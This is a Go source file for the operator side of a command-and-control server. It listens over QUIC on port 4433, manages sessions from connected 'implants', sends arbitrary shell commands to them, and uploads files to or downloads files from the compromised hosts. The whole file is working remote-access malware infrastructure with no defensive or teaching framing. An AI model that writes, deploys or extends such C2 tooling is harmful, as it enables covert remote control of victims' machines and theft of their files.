package main

import (
	"bufio"
	"context"
	"crypto/ecdsa"
	"crypto/elliptic"
	"crypto/rand"
	"crypto/tls"
	"crypto/x509"
	"encoding/pem"
	"fmt"
	"math/big"
	"os"
	"strconv"
	"strings"
	"sync"
	"time"

	"github.com/quic-go/quic-go"
	"quic_listener/shared"
)

type Session struct {
	ID     int
	Conn   *quic.Conn
	Stream *quic.Stream
}

var (
	sessions   = make(map[int]*Session)
	sessionMu  sync.Mutex
	nextID     = 1
	activeID   = 0
	responseCh = make(chan string, 1)
	transferCh = make(chan error, 1)
	dlFile     *os.File
	dlPath     string
	dlReceived int64
)

func generateTLSConfig() (*tls.Config, error) {
	key, err := ecdsa.GenerateKey(elliptic.P256(), rand.Reader)
	if err != nil {
		return nil, err
	}

	template := x509.Certificate{
		SerialNumber: big.NewInt(1),
		NotBefore:    time.Now(),
		NotAfter:     time.Now().Add(365 * 24 * time.Hour),
	}

	certDER, err := x509.CreateCertificate(rand.Reader, &template, &template, &key.PublicKey, key)
	if err != nil {
		return nil, err
	}

	certPEM := pem.EncodeToMemory(&pem.Block{Type: "CERTIFICATE", Bytes: certDER})
	keyDER, err := x509.MarshalECPrivateKey(key)
	if err != nil {
		return nil, err
	}
	keyPEM := pem.EncodeToMemory(&pem.Block{Type: "EC PRIVATE KEY", Bytes: keyDER})

	tlsCert, err := tls.X509KeyPair(certPEM, keyPEM)
	if err != nil {
		return nil, err
	}

	return &tls.Config{
		Certificates: []tls.Certificate{tlsCert},
		NextProtos:   []string{"h3"},
	}, nil
}

func main() {
	tlsConfig, err := generateTLSConfig()
	if err != nil {
		fmt.Println("[!] TLS error:", err)
		os.Exit(1)
	}

	listener, err := quic.ListenAddr("0.0.0.0:4433", tlsConfig, &quic.Config{
		MaxIdleTimeout: 10 * time.Minute,
	})
	if err != nil {
		fmt.Println("[!] Listen error:", err)
		os.Exit(1)
	}

	fmt.Println("[*] QUIC listener started on :4433")
	fmt.Println("[*] Type 'help' for available commands")
	fmt.Println()

	go acceptLoop(listener)
	cli()
}

func acceptLoop(listener *quic.Listener) {
	for {
		conn, err := listener.Accept(context.Background())
		if err != nil {
			continue
		}
		go handleConnection(conn)
	}
}

func handleConnection(conn *quic.Conn) {
	stream, err := conn.AcceptStream(context.Background())
	if err != nil {
		return
	}

	sessionMu.Lock()
	id := nextID
	nextID++
	sessions[id] = &Session{ID: id, Conn: conn, Stream: stream}
	sessionMu.Unlock()

	fmt.Printf("\n[+] Session %d opened from %s\n", id, conn.RemoteAddr())

	go readLoop(id)
}

func readLoop(id int) {
	sessionMu.Lock()
	s := sessions[id]
	sessionMu.Unlock()

	for {
		msg, err := shared.ReadMessage(s.Stream)
		if err != nil {
			fmt.Printf("\n[-] Session %d disconnected\n", id)
			sessionMu.Lock()
			delete(sessions, id)
			if activeID == id {
				activeID = 0
			}
			sessionMu.Unlock()
			return
		}

		switch msg.Type {
		case shared.MsgShellOutput:
			select {
			case responseCh <- string(msg.Payload):
			default:
				fmt.Print(string(msg.Payload))
			}

		case shared.MsgDownloadData:
			if dlFile != nil {
				n, writeErr := dlFile.Write(msg.Payload)
				dlReceived += int64(n)
				if writeErr != nil {
					dlFile.Close()
					dlFile = nil
					select {
					case transferCh <- writeErr:
					default:
					}
				}
			}

		case shared.MsgDownloadDone:
			if dlFile != nil {
				dlFile.Close()
				dlFile = nil
			}
			if len(msg.Payload) > 0 {
				os.Remove(dlPath)
				select {
				case transferCh <- fmt.Errorf("%s", string(msg.Payload)):
				default:
				}
			} else {
				select {
				case transferCh <- nil:
				default:
				}
			}

		case shared.MsgBeacon:

		}
	}
}

func cli() {
	scanner := bufio.NewScanner(os.Stdin)

	for {
		if activeID > 0 {
			fmt.Printf("session(%d)> ", activeID)
		} else {
			fmt.Print("server> ")
		}

		if !scanner.Scan() {
			return
		}
		line := strings.TrimSpace(scanner.Text())
		if line == "" {
			continue
		}

		parts := strings.SplitN(line, " ", 3)
		cmd := parts[0]

		switch cmd {
		case "help":
			printHelp()

		case "sessions":
			listSessions()

		case "interact":
			if len(parts) < 2 {
				fmt.Println("Usage: interact <id>")
				continue
			}
			interactSession(parts[1])

		case "background":
			activeID = 0

		case "upload":
			if activeID == 0 {
				fmt.Println("[-] No active session")
				continue
			}
			if len(parts) < 3 {
				fmt.Println("Usage: upload <local_path> <remote_path>")
				continue
			}
			uploadFile(parts[1], parts[2])

		case "download":
			if activeID == 0 {
				fmt.Println("[-] No active session")
				continue
			}
			if len(parts) < 3 {
				fmt.Println("Usage: download <remote_path> <local_path>")
				continue
			}
			downloadFile(parts[1], parts[2])

		case "kill":
			if len(parts) < 2 {
				fmt.Println("Usage: kill <id>")
				continue
			}
			killSession(parts[1])

		case "exit":
			fmt.Println("[*] Shutting down")
			os.Exit(0)

		default:
			if activeID == 0 {
				fmt.Println("[-] No active session. Use 'interact <id>' first")
				continue
			}
			sendShellCmd(line)
		}
	}
}

func printHelp() {
	fmt.Println()
	fmt.Println("  sessions                            List connected implants")
	fmt.Println("  interact <id>                       Switch to a session")
	fmt.Println("  background                          Return to server prompt")
	fmt.Println("  upload <local_path> <remote_path>   Upload file to implant")
	fmt.Println("  download <remote_path> <local_path> Download file from implant")
	fmt.Println("  kill <id>                           Terminate a session")
	fmt.Println("  exit                                Shut down server")
	fmt.Println()
	fmt.Println("  Any other input executes as a shell command on the active implant.")
	fmt.Println()
}

func listSessions() {
	sessionMu.Lock()
	defer sessionMu.Unlock()

	if len(sessions) == 0 {
		fmt.Println("No active sessions")
		return
	}

	fmt.Println()
	for id, s := range sessions {
		marker := " "
		if id == activeID {
			marker = "*"
		}
		fmt.Printf("  %s %d  %s\n", marker, id, s.Conn.RemoteAddr())
	}
	fmt.Println()
}

func interactSession(idStr string) {
	id, err := strconv.Atoi(idStr)
	if err != nil {
		fmt.Println("[-] Invalid ID")
		return
	}

	sessionMu.Lock()
	defer sessionMu.Unlock()

	if _, ok := sessions[id]; ok {
		activeID = id
		fmt.Printf("[*] Interacting with session %d\n", id)
	} else {
		fmt.Println("[-] Session not found")
	}
}

func killSession(idStr string) {
	id, err := strconv.Atoi(idStr)
	if err != nil {
		fmt.Println("[-] Invalid ID")
		return
	}

	sessionMu.Lock()
	s, ok := sessions[id]
	if ok {
		shared.WriteMessage(s.Stream, shared.Message{Type: shared.MsgExit})
		s.Conn.CloseWithError(0, "killed")
		delete(sessions, id)
		if activeID == id {
			activeID = 0
		}
	}
	sessionMu.Unlock()

	if ok {
		fmt.Printf("[*] Session %d killed\n", id)
	} else {
		fmt.Println("[-] Session not found")
	}
}

func getActiveStream() (*quic.Stream, bool) {
	sessionMu.Lock()
	defer sessionMu.Unlock()

	s, ok := sessions[activeID]
	if !ok {
		activeID = 0
		return nil, false
	}
	return s.Stream, true
}

func sendShellCmd(line string) {
	stream, ok := getActiveStream()
	if !ok {
		fmt.Println("[-] Session no longer active")
		return
	}

	err := shared.WriteMessage(stream, shared.Message{
		Type:    shared.MsgShellCmd,
		Payload: []byte(line),
	})
	if err != nil {
		fmt.Println("[-] Send error:", err)
		return
	}

	select {
	case resp := <-responseCh:
		fmt.Print(resp)
	case <-time.After(30 * time.Second):
		fmt.Println("[-] Command timed out")
	}
}

func uploadFile(localPath, remotePath string) {
	data, err := os.ReadFile(localPath)
	if err != nil {
		fmt.Println("[-] Cannot read file:", err)
		return
	}

	stream, ok := getActiveStream()
	if !ok {
		fmt.Println("[-] Session no longer active")
		return
	}

	header := fmt.Sprintf("%s|%d", remotePath, len(data))
	err = shared.WriteMessage(stream, shared.Message{
		Type:    shared.MsgUploadReq,
		Payload: []byte(header),
	})
	if err != nil {
		fmt.Println("[-] Send error:", err)
		return
	}

	chunkSize := 4096
	sent := 0
	for i := 0; i < len(data); i += chunkSize {
		end := i + chunkSize
		if end > len(data) {
			end = len(data)
		}
		err = shared.WriteMessage(stream, shared.Message{
			Type:    shared.MsgUploadData,
			Payload: data[i:end],
		})
		if err != nil {
			fmt.Println("[-] Upload error:", err)
			return
		}
		sent = end
	}

	shared.WriteMessage(stream, shared.Message{Type: shared.MsgUploadDone})

	select {
	case resp := <-responseCh:
		fmt.Print(resp)
	case <-time.After(30 * time.Second):
		fmt.Printf("[-] Upload timed out (%d/%d bytes sent)\n", sent, len(data))
	}
}

func downloadFile(remotePath, localPath string) {
	stream, ok := getActiveStream()
	if !ok {
		fmt.Println("[-] Session no longer active")
		return
	}

	var err error
	dlFile, err = os.Create(localPath)
	if err != nil {
		fmt.Println("[-] Cannot create file:", err)
		return
	}
	dlPath = localPath
	dlReceived = 0

	err = shared.WriteMessage(stream, shared.Message{
		Type:    shared.MsgDownloadReq,
		Payload: []byte(remotePath),
	})
	if err != nil {
		dlFile.Close()
		dlFile = nil
		os.Remove(dlPath)
		fmt.Println("[-] Send error:", err)
		return
	}

	fmt.Println("[*] Downloading...")

	select {
	case err := <-transferCh:
		if err != nil {
			fmt.Println("[-] Download failed:", err)
		} else {
			fmt.Printf("[+] Downloaded %d bytes to %s\n", dlReceived, localPath)
		}
	case <-time.After(5 * time.Minute):
		if dlFile != nil {
			dlFile.Close()
			dlFile = nil
		}
		fmt.Println("[-] Download timed out")
	}
}
